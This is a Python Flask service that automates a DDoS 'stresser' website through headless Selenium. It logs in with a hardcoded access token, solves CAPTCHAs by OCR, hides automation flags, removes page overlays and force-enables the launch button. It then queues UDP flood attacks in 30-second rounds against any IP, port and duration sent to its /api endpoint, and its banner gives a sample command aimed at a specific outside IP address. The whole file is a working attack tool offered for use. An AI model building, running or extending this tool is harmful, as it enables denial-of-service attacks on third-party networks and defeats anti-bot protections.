from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import subprocess
import os

app = Flask(__name__)
task_queue = queue.Queue()

# ==================== CONFIGURATION ====================
BASE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "ab6488e5e0fe2ef42f96b5a90c4fdd0d744372ea94b44ab5f954e45dfec4267a"  # Replace with your token
# ==================== END CONFIGURATION ====================

driver = None
wait = None

def install_tesseract():
    """Install Tesseract OCR for CAPTCHA"""
    try:
        subprocess.run(["sudo", "apt", "update"], capture_output=True)
        subprocess.run(["sudo", "apt", "install", "-y", "tesseract-ocr"], capture_output=True)
        print("[+] Tesseract OCR installed")
        return True
    except:
        print("[!] Tesseract not installed, CAPTCHA may need manual input")
        return False

def solve_captcha_ocr():
    """Solve CAPTCHA using OCR"""
    try:
        # Find CAPTCHA image
        captcha_selectors = [
            "//img[contains(@src, 'captcha')]",
            "//img[contains(@src, 'Captcha')]",
            "//img[contains(@alt, 'captcha')]",
            "//div[contains(@class, 'captcha')]//img",
            "img[src*='captcha']",
            "img[src*='Captcha']"
        ]
        
        captcha_img = None
        for selector in captcha_selectors:
            try:
                if selector.startswith("//"):
                    captcha_img = driver.find_element(By.XPATH, selector)
                else:
                    captcha_img = driver.find_element(By.CSS_SELECTOR, selector)
                print("[+] Found CAPTCHA image")
                break
            except:
                continue
        
        if captcha_img:
            # Save CAPTCHA image
            captcha_img.screenshot("/tmp/captcha.png")
            
            # Use Tesseract OCR
            result = subprocess.run(
                ['tesseract', '/tmp/captcha.png', 'stdout', '--psm', '8',
                 '-c', 'tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'],
                capture_output=True, text=True
            )
            captcha_text = result.stdout.strip().upper()
            captcha_text = ''.join(c for c in captcha_text if c.isalnum())
            
            if captcha_text and len(captcha_text) >= 3:
                print(f"[+] OCR solved CAPTCHA: {captcha_text}")
                
                # Find CAPTCHA input
                input_selectors = [
                    "//input[@name='captcha']",
                    "//input[@id='captcha']",
                    "//input[contains(@placeholder, 'captcha')]",
                    "input[name='captcha']",
                    "input[id='captcha']"
                ]
                
                for selector in input_selectors:
                    try:
                        if selector.startswith("//"):
                            captcha_input = driver.find_element(By.XPATH, selector)
                        else:
                            captcha_input = driver.find_element(By.CSS_SELECTOR, selector)
                        captcha_input.clear()
                        captcha_input.send_keys(captcha_text)
                        print(f"[+] CAPTCHA auto-filled")
                        time.sleep(1)
                        return True
                    except:
                        continue
            
            print("[!] OCR failed, manual CAPTCHA required")
            return False
        
        print("[!] No CAPTCHA found")
        return True
        
    except Exception as e:
        print(f"[-] CAPTCHA error: {e}")
        return False

def setup_browser():
    """Setup Chrome browser"""
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(ChromeDriverManager().install())
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def init_session():
    """Initialize session with CAPTCHA handling"""
    global driver, wait
    print("[*] Initializing Session...")
    
    # Install Tesseract for CAPTCHA
    install_tesseract()
    
    driver = setup_browser()
    wait = WebDriverWait(driver, 30)
    
    try:
        # Go to auth page
        print(f"[*] Loading {BASE_URL}/auth")
        driver.get(f"{BASE_URL}/auth")
        time.sleep(5)
        
        # Handle CAPTCHA
        print("[*] Checking for CAPTCHA...")
        solve_captcha_ocr()
        
        # Enter access token
        key_input = wait.until(EC.presence_of_element_located((By.ID, "accessKey")))
        key_input.clear()
        key_input.send_keys(ACCESS_TOKEN)
        print("[+] Access token entered")
        time.sleep(2)
        
        # Click login
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
        print("[+] Login clicked")
        
        # Handle CAPTCHA after login
        time.sleep(3)
        solve_captcha_ocr()
        
        # Wait for redirect
        time.sleep(8)
        
        # Go to dashboard
        driver.get(f"{BASE_URL}/dashboard")
        time.sleep(5)
        print("[+] Dashboard loaded")
        return True
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        return False

def clear_field(element):
    """Clear input field"""
    try:
        element.click()
        element.send_keys(Keys.CONTROL + "a")
        element.send_keys(Keys.BACKSPACE)
        time.sleep(0.2)
    except:
        try:
            element.clear()
        except:
            pass

def launch_attack(target_ip, target_port, duration):
    """Launch attack with CAPTCHA handling"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack hub
        driver.get(f"{BASE_URL}/attack-hub")
        time.sleep(5)
        print("[+] Attack hub loaded")
        
        # Handle CAPTCHA on attack page
        print("[*] Checking for CAPTCHA on attack page...")
        solve_captcha_ocr()
        
        # Remove overlays
        driver.execute_script("""
            var overlays = document.querySelectorAll('.mud-overlay');
            overlays.forEach(el => el.remove());
        """)
        time.sleep(0.5)
        
        # Fill IP
        ip_input = driver.find_element(By.CSS_SELECTOR, "input[placeholder='127.0.0.1']")
        clear_field(ip_input)
        ip_input.send_keys(target_ip)
        print(f"[+] IP set: {target_ip}")
        time.sleep(0.5)
        
        # Fill Port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        clear_field(port_input)
        port_input.send_keys(str(target_port))
        print(f"[+] Port set: {target_port}")
        time.sleep(0.5)
        
        # Select UDP-FREE method
        try:
            udp_btns = driver.find_elements(By.XPATH, "//button[contains(text(), 'UDP-FREE')]")
            for btn in udp_btns:
                if "UDP-FREE" in btn.text or "UDP" in btn.text:
                    driver.execute_script("arguments[0].click();", btn)
                    print("[+] Method: UDP-FREE selected")
                    break
        except:
            print("[!] Method selection skipped")
        time.sleep(0.5)
        
        # Set duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            clear_field(duration_inputs[1])
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration set: {duration}s")
        time.sleep(0.5)
        
        # Final CAPTCHA check before launch
        print("[*] Final CAPTCHA check...")
        solve_captcha_ocr()
        
        # Click execute/launch
        execute_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        driver.execute_script("arguments[0].removeAttribute('disabled');", execute_btn)
        time.sleep(0.5)
        driver.execute_script("arguments[0].click();", execute_btn)
        
        print(f"[✓] Attack sent to {target_ip}:{target_port}!")
        return True
        
    except Exception as e:
        print(f"[-] Attack Error: {e}")
        return False

def worker():
    """Background worker for attack queue"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            # Each attack round is 30 seconds max
            attack_duration = 30
            rounds = total_time // attack_duration
            remainder = total_time % attack_duration
            
            for round_num in range(rounds):
                if round_num > 0:
                    print(f"[*] Waiting 30 seconds before next round...")
                    time.sleep(30)
                
                print(f"\n[*] Round {round_num + 1}/{rounds}")
                success = launch_attack(target_ip, target_port, attack_duration)
                
                if not success:
                    print(f"[-] Round {round_num + 1} failed!")
                    break
            
            if remainder > 0 and success:
                if rounds > 0:
                    time.sleep(30)
                print(f"\n[*] Final round: {remainder}s")
                launch_attack(target_ip, target_port, remainder)
            
            print(f"\n[✓] Attack completed for {target_ip}:{target_port}!")
            
        except Exception as e:
            print(f"[-] Worker Error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    """Main API endpoint"""
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip:
        return jsonify({"status": "error", "message": "IP required"}), 400
    if not port:
        return jsonify({"status": "error", "message": "Port required"}), 400
    if not requested_time:
        return jsonify({"status": "error", "message": "Time required"}), 400
    
    try:
        port = int(port)
        duration = int(requested_time)
    except ValueError:
        return jsonify({"status": "error", "message": "Port and Time must be numbers"}), 400
    
    if duration < 10:
        return jsonify({"status": "error", "message": "Minimum time is 10 seconds"}), 400
    if duration > 400:
        return jsonify({"status": "error", "message": "Maximum time is 400 seconds"}), 400
    
    task_queue.put((ip, port, duration))
    rounds = max(1, duration // 30)
    if duration % 30 > 0:
        rounds += 1
    
    print(f"[+] Queued: {ip}:{port} for {duration}s (Queue: {task_queue.qsize()})")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "rounds": rounds,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "queue_size": task_queue.qsize(),
        "website": BASE_URL
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API - AUTO CAPTCHA VERSION")
    print("="*60)
    print(f"Website: {BASE_URL}")
    print(f"Token: {ACCESS_TOKEN[:20]}...")
    print("="*60)
    
    if not init_session():
        print("[-] Failed to initialize")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n🤖 AUTO CAPTCHA FEATURES:")
    print("   ✅ Login page CAPTCHA - Auto solved")
    print("   ✅ Attack page CAPTCHA - Auto solved")
    print("   ✅ Pre-launch CAPTCHA - Auto solved")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=104.29.138.132&port=80&time=60'")
    print("\n📊 Check Health:")
    print("   curl 'http://localhost:5001/health'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False, threaded=True)